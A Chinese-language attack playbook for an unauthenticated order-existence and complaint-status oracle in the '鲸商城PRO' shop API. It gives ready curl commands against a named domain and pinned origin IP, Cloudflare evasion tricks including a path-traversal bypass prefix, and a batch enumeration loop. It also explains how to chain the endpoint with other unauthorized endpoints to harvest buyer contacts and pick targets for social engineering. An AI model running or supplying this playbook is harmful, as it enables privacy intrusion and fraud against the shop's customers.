# 鲸商城PRO /shopApi/Order/checkNeedComplaintPwd 未授权订单/投诉状态 oracle

## 0. 结论

买家端投诉前置接口 `POST /shopApi/Order/checkNeedComplaintPwd` 只接收 `trade_no` 一个字段：

- 不需要 Cookie / 账号 / 登录态；
- 不需要 ticket、图形验证码、人机验证；
- **不校验订单归属**：已绑定 contact=A 的会话，对 contact=B 的订单仍照常给出判断结果。

返回两种可区分文案，构成「订单是否存在 + 是否已有投诉」的二值 oracle：

| 输入 | HTTP | 长度 | msg | 判读 |
|---|---|---|---|---|
| 真实存在且无投诉的单号 | 200 | ~70B | 不存在投诉订单 | 单号有效，当前无投诉 |
| 不存在的单号 | 200 | ~67B | 不存在该订单 | 单号无效（阴性对照） |

对比：同一会话调用 `/shopApi/Order/complaintInfo`（同一 `trade_no`）会返回 ~91B「请使用联系方式重新查询后操作」，说明该站**确实存在**会话↔contact 绑定校验，而 `checkNeedComplaintPwd` 这条路径上没有。

## 1. 前置条件

- 目标是鲸商城PRO / 同类 ThinkPHP8 商城，买家端 `/shopApi/` 路由可达；
- 零凭据；PHPSESSID 有无都行（实测无 Cookie 亦返回同样结果）；
- 目标在 Cloudflare/CDN 后时：
  - `curl` 必须 `--noproxy '*'`（平台代理出口会吃 Managed Challenge / 造出假 200）；
  - 用 `--resolve <HOST>:443:<ORIGIN_IP>` 钉源站最稳；
  - **不要**用 Python `urllib`/`requests` 直打，TLS 指纹会被 CF 403（脚本里改成 `subprocess` 调 curl）；
- 串行请求间隔 ≥ 3.5s，否则 CF 1015 / 429。

## 2. 最小手工复现

```bash
HOST=f.sdyck.com          # 换成目标域
IP=16.162.16.241          # 源站 IP，--resolve 钉住
BASE="https://$HOST"

# ① 阳性：一个真实存在的单号（无投诉）
curl -s -k --noproxy '*' --resolve "$HOST:443:$IP" \
  -o /tmp/r1 -w '[%{http_code} %{size_download}]\n' \
  -X POST "$BASE/shopApi/Order/checkNeedComplaintPwd" \
  -H 'Content-Type: application/json' \
  -d '{"trade_no":"<真实单号>"}'
cat /tmp/r1
# => 200 / 70B  {"code":0,"msg":"不存在投诉订单","time":<epoch>,"data":null}

# ② 阴性对照：随便编一个不存在的单号
curl -s -k --noproxy '*' --resolve "$HOST:443:$IP" \
  -o /tmp/r2 -w '[%{http_code} %{size_download}]\n' \
  -X POST "$BASE/shopApi/Order/checkNeedComplaintPwd" \
  -H 'Content-Type: application/json' \
  -d '{"trade_no":"ZZ999999ZZZZZZ"}'
cat /tmp/r2
# => 200 / 67B  {"code":0,"msg":"不存在该订单","time":<epoch>,"data":null}
```

两条长度不同（70 vs 67）、文案不同，就说明是**按单号真实存在性分叉**，不是统一拦截页。

## 3. 归属校验对照（把结论从「信息泄露」钉成「无归属校验」）

```bash
# 3.1 先用图形验证码链路拿 ticket，让当前会话绑定 contact=A
#     接口：POST /shopApi/Common/captchaStart -> GET captchaImg -> POST captchaCheck
#     然后用关键词（联系方式片段）调 /shopApi/Order/list 完成绑定，详见 kb 631
curl -s -k --noproxy '*' -b jar.txt -c jar.txt \
  -X POST "$BASE/shopApi/Order/list" -H 'Content-Type: application/json' \
  -d '{"status":999,"current":1,"pageSize":20,"keywords":"<contact A 的联系方式>","ticket":"<ticket>"}'

# 3.2 对一个属于 contact=B 的真实单号打本接口 —— 仍回 70B，说明不看归属
curl -s -k --noproxy '*' -b jar.txt -c jar.txt --resolve "$HOST:443:$IP" \
  -o /tmp/r3 -w '[%{http_code} %{size_download}]\n' \
  -X POST "$BASE/shopApi/Order/checkNeedComplaintPwd" \
  -H 'Content-Type: application/json' -d '{"trade_no":"<contact B 的单号>"}'
cat /tmp/r3     # => 70B 「不存在投诉订单」

# 3.3 对照：同一会话、同一单号打 complaintInfo，应被绑定门拦下
curl -s -k --noproxy '*' -b jar.txt -c jar.txt --resolve "$HOST:443:$IP" \
  -o /tmp/r4 -w '[%{http_code} %{size_download}]\n' \
  -X POST "$BASE/shopApi/Order/complaintInfo" \
  -H 'Content-Type: application/json' -d '{"trade_no":"<contact B 的单号>"}'
cat /tmp/r4     # => 91B 「请使用联系方式重新查询后操作」
```

3.2 通、3.3 被拦 ⇒ 绑定校验是**存在但漏在 checkNeedComplaintPwd 上**，可以确认不是「全站都没有会话绑定」导致的误判。

## 4. 判据速查

| 观察 | 判读 |
|---|---|
| 200 + 70B「不存在投诉订单」 | 单号存在、当前无投诉 ⇒ 该条成立 |
| 200 + 67B「不存在该订单」 | 单号不存在（阴性对照有效） |
| 两种响应同时出现、长度稳定 | 存在性 oracle 成立 |
| 所有单号都是同一文案/同一长度 | **不成立**，是统一返回，换存在性已知的单号再试 |
| 91B「请使用联系方式重新查询后操作」 | 打成了 `/shopApi/Order/complaintInfo`，不是本接口 |
| 403 + `cf-mitigated: challenge` | 走了代理或 Python TLS 指纹，改 `curl --noproxy '*'` + `--resolve` |
| 404 + ~2308B ThinkPHP「File Not Found」 | 路径/大小写写错（控制器 `Order`） |

## 5. 批量用法

单号来源只有两种：泄露渠道，或同产品自身的未授权检索 `/shopApi/Order/list`（kb 631，可用自动化解验证码 + 无归属 ticket 检索全站订单）。拿到 candidate 列表后逐条过本接口，即可

1. 剔除无效单号（67B）；
2. 筛出「存在且当前无投诉」的订单（70B）——这批订单的售后流程还没被触发，适合作为后续社工/业务动作的候选。

```bash
while read -r NO; do
  curl -s -k --noproxy '*' --resolve "$HOST:443:$IP" -o /tmp/o -w "%{size_download} " \
    -X POST "$BASE/shopApi/Order/checkNeedComplaintPwd" \
    -H 'Content-Type: application/json' -d "{\"trade_no\":\"$NO\"}"
  echo "$NO $(head -c 120 /tmp/o)"
  sleep 3.5
done < trade_nos.txt
# 70 -> 有效且无投诉；67 -> 无效
```

## 6. 影响与定级

- 匿名即可判定任意单号是否存在、是否已有投诉，无频率门槛以外的人机/鉴权门槛；
- 本身只泄露「业务状态」，单号隐私性有限（需先持有单号），故定 **low**；
- 与 `/shopApi/Order/list`（未授权检索全站订单）/ `/Order/info`（回吐买家 contact）组合后，构成「订单检索 → 单号有效性+投诉状态筛选 → 联系方式」的完整链路，实际危害随组合上升。

## 7. 常见失败原因

1. **403 Managed Challenge**：本机有系统代理或用了 Python requests/urllib。改 `curl --noproxy '*'`，必要时 `/.well-known/..%2f<path>` 前缀旁路（见 CF 旁路条目）。
2. **路径大小写**：`/shopApi/Order/checkNeedComplaintPwd`（`Order` 首字母大写，动作驼峰）。
3. **拿不到「存在」样本**：需先通过 `/shopApi/Order/list` 或公开渠道获得一个真实单号；随机猜的号段不会命中（单号含时间戳+随机段，不可枚举）。
4. **所有请求都 70B**：注意是否服务端对任意字符串都回同一文案，务必先跑 67B 阴性对照。
5. **请求过快**：CF 1015（`error code: 1015`）或 429，串行放慢。